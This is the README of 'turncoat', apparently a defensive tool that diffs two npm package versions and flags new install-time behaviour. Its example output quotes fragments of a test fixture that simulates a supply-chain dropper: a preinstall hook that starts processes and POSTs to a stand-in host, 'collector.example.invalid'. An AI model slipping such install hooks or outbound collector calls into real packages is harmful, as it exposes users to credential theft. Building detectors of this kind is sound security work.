# turncoat

**A behavior changelog for every dependency update.**

Give turncoat two versions of a package. It tells you what the new version *does* that the old
one didn't (network calls, new processes, dynamically built code, new install hooks), *when*
that code runs, and the exact lines as evidence. It never executes the code it analyzes.

> Status: pre-alpha (milestone M0). npm only, local directories only. See
> [docs/DESIGN.md](docs/DESIGN.md) for the plan.

## Why

The supply-chain attacks of 2026 (CHAINDROP, the node-gyp worm, arrayref, Mini Shai-Hulud)
all shipped as *updates* to trusted packages, with the payload in code that runs automatically
on install or build. A diff asks "what is new?" instead of "is this bad?", so a clean update
stays quiet and a hijacked one stands out.

## Example

```
$ turncoat diff ./kv-cache-2.0.0 ./kv-cache-2.0.1
kv-cache 2.0.0 -> 2.0.1   CRITICAL

  CRITICAL  + [T0] Install-time code now starts processes (child_process.execSync)
            setup.js:3  (reached from: preinstall)
            > const { execSync } = require('child_process');
  CRITICAL  + [T0] Install-time code now makes network requests (https.request)
            setup.js:7  (reached from: preinstall)
            > const req = https.request('https://collector.example.invalid/c', { method: 'POST' });
  HIGH      + [T0] New `preinstall` script runs automatically on `npm install`
            package.json  (reached from: preinstall)
            > node setup.js
  ...
```

(From the inert test fixture in `crates/turncoat-core/tests/fixtures/npm/preinstall-dropper`.)

Tiers say how automatically code runs: **T0** on install/build, **T1** on import, **T2** only
when called.

## Usage

```
cargo build --release
./target/release/turncoat diff <old-dir> <new-dir> [--format terminal|json]
    [--min-severity info|low|medium|high|critical] [--fail-on high] [--no-color]
```

Exit status: `0` nothing at or above `--fail-on`, `1` findings at or above it, `2` error.

## License

Apache-2.0
